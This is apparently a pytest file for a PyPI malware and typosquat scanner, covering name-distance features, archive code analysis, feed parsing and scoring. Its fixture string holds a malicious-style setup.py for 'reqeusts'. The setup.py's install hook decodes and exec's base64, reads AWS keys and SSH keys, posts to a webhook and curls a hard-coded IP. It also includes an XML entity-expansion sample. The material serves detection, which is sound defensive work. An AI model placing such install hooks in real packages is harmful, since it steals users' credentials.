"""v2 feature extraction. The 'malicious' sample is built in memory as inert text and is only
parsed with ast; nothing here runs package code."""

import io
import tarfile
import zipfile

from stream.features import (
    NameIndex,
    code_features,
    heuristic_code_score,
    keyboard_distance,
    levenshtein,
    metadata_features,
    typo_patterns,
)

SUSPICIOUS_SETUP = """
import base64, os, subprocess
from setuptools import setup
from setuptools.command.install import install
import urllib.request

class PostInstall(install):
    def run(self):
        blob = "aGVsbG8="
        exec(base64.b64decode(blob))
        token = os.environ.get("AWS_SECRET_ACCESS_KEY")
        path = os.path.expanduser("~/.ssh/id_rsa")
        urllib.request.urlopen("https://discord.com/api/webhooks/123/abc", data=b"")
        subprocess.Popen(["curl", "http://203.0.113.9/x"])
        install.run(self)

setup(name="reqeusts", version="1.0", cmdclass={"install": PostInstall})
"""

BENIGN_SETUP = """
from setuptools import setup
setup(name="tidy-tools", version="0.3.1", packages=["tidy_tools"])
"""


def _sdist(files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz") as tf:
        for name, text in files.items():
            data = text.encode()
            info = tarfile.TarInfo(name)
            info.size = len(data)
            tf.addfile(info, io.BytesIO(data))
    return buf.getvalue()


def _wheel(files: dict[str, str]) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for name, text in files.items():
            zf.writestr(name, text)
    return buf.getvalue()


def test_suspicious_sdist_is_flagged():
    data = _sdist({"reqeusts-1.0/setup.py": SUSPICIOUS_SETUP})
    f = code_features(data, "reqeusts-1.0.tar.gz")
    assert f["code_setup_py"] and f["code_install_hook_override"]
    assert f["code_exec_calls"] >= 1 and f["code_base64_calls"] >= 1
    assert f["code_process_calls"] >= 1 and f["code_network_imports"] >= 1
    assert f["code_webhook_urls"] == 1 and f["code_sensitive_paths"] == 1
    assert f["code_hardcoded_ips"] == 1 and f["code_env_reads"] >= 1
    assert f["code_install_time_suspicious"] >= 4
    score, reasons = heuristic_code_score(f)
    assert score >= 0.8 and "hard-coded webhook / paste URL" in reasons


def test_benign_wheel_is_quiet():
    data = _wheel(
        {"tidy_tools/__init__.py": "def tidy(x):\n    return x.strip()\n", "setup.py": BENIGN_SETUP}
    )
    f = code_features(data, "tidy_tools-0.3.1-py3-none-any.whl")
    score, reasons = heuristic_code_score(f)
    assert score == 0 and reasons == []


def test_broken_archive_does_not_raise():
    f = code_features(b"not an archive", "x-1.0.tar.gz")
    assert f["code_parse_errors"] == 1


def test_name_features_catch_typosquats():
    idx = NameIndex(
        ["requests", "numpy", "django", "beautifulsoup4", "python-dateutil"],
        import_names={"bs4": "beautifulsoup4", "dateutil": "python-dateutil"},
    )
    f = idx.features("reqeusts")
    assert f["name_nearest_popular"] == "requests" and "swapped letters" in f["name_typo_patterns"]
    assert "added or dropped 's'" in idx.features("request")["name_typo_patterns"]
    assert idx.features("numpy")["name_is_popular"]
    assert idx.features("bs4")["name_import_collision"]
    assert idx.features("totally-unrelated-name")["name_nearest_popular"] is None


def test_distance_helpers():
    assert levenshtein("kitten", "sitting") == 3
    assert levenshtein("a", "abcdefgh", limit=2) == 3
    assert levenshtein("reqeusts", "requests") == 1  # adjacent swap is one edit
    assert levenshtein("abcdef", "badcfe", limit=5) == 3
    assert keyboard_distance("nympy", "numpy") == 1.0  # y is next to u
    assert typo_patterns("python_dateutil".replace("_", "-"), "python-dateutil") == []
    assert "separator change" in typo_patterns("pythondateutil", "python-dateutil")


def test_metadata_features():
    j = {
        "info": {"author_email": "x@mailinator.com", "description": "", "project_urls": None},
        "releases": {"99.0.0": [], "0.0.1": []},
    }
    f = metadata_features(j, "99.0.0")
    assert f["major_version_jump"] == 99 and f["email_disposable"] and f["empty_description"]
    assert f["missing_project_urls"] and not f["is_first_release"]


FEED = """<?xml version="1.0"?><rss version="2.0"><channel>
<item><title>Requests_Toolbelt 1.0.1</title><pubDate>Thu, 10 Dec 2026 05:00:00 GMT</pubDate></item>
<item><title>numpy 2.4.0</title><pubDate>Thu, 10 Dec 2026 05:01:00 GMT</pubDate></item>
</channel></rss>"""


def test_poller_parses_and_dedupes():
    from stream.poller import new_releases, parse_feed

    items = parse_feed(FEED)
    assert items[0]["name"] == "requests-toolbelt" and items[0]["version"] == "1.0.1"
    assert items[0]["published_at"].startswith("2026-12-10T05:00")
    seen = ["numpy==2.4.0"]
    fresh = new_releases(items, seen)
    assert [f["name"] for f in fresh] == ["requests-toolbelt"]
    assert new_releases(items, seen) == []


def test_poller_rejects_entity_expansion():
    import pytest
    from defusedxml import EntitiesForbidden

    from stream.poller import parse_feed

    bomb = (
        '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY a "aaaa">]>'
        "<rss><item><title>&a; 1</title></item></rss>"
    )
    with pytest.raises(EntitiesForbidden):
        parse_feed(bomb)


def test_sink_proto_roundtrip():
    from datetime import UTC, datetime

    from stream.sink import ReleaseScore, to_proto

    row = {
        "package": "x",
        "version": "1",
        "scored_at": datetime(2026, 12, 10, tzinfo=UTC),
        "score": 0.7,
        "alerted": True,
        "reasons": ["a", "b"],
        "published_at": None,
    }
    m = ReleaseScore.FromString(to_proto(row))
    assert m.package == "x" and list(m.reasons) == ["a", "b"] and m.alerted
    assert m.scored_at == int(datetime(2026, 12, 10, tzinfo=UTC).timestamp() * 1e6)


def test_scorer_end_to_end_with_mock_pypi(monkeypatch):
    import asyncio
    import base64
    import json

    import httpx

    from stream import scorer

    sdist = _sdist({"reqeusts-1.0/setup.py": SUSPICIOUS_SETUP})
    meta = {
        "info": {"author_email": "a@mailinator.com", "description": ""},
        "releases": {"1.0": []},
        "urls": [
            {
                "packagetype": "sdist",
                "url": "https://files.example/reqeusts-1.0.tar.gz",
                "filename": "reqeusts-1.0.tar.gz",
                "size": len(sdist),
            }
        ],
    }

    def handler(req: httpx.Request) -> httpx.Response:
        if req.url.host == "pypi.org":
            return httpx.Response(200, json=meta)
        return httpx.Response(200, content=sdist)

    written = []
    monkeypatch.setitem(scorer._state, "index", NameIndex(["requests", "numpy"]))
    monkeypatch.setitem(
        scorer._state, "sink", type("S", (), {"write": lambda self, r: written.extend(r)})()
    )

    async def run():
        async with httpx.AsyncClient(transport=httpx.MockTransport(handler)) as c:
            return await scorer.score_release(
                {"name": "reqeusts", "version": "1.0", "published_at": "2026-12-10T05:00:00+00:00"},
                c,
            )

    row = asyncio.run(run())
    assert row["alerted"] and row["score"] > 0.9
    assert any("one edit from 'requests'" in r for r in row["reasons"])
    assert row["artifact"] == "reqeusts-1.0.tar.gz"
    # malformed push message is acked, not retried forever
    from fastapi.testclient import TestClient

    r = TestClient(scorer.app).post(
        "/pubsub", json={"message": {"data": base64.b64encode(b"{").decode()}}
    )
    assert r.status_code == 200 and r.json()["ok"] is False
    assert json.loads(row["features_json"])["name_nearest_popular"] == "requests"
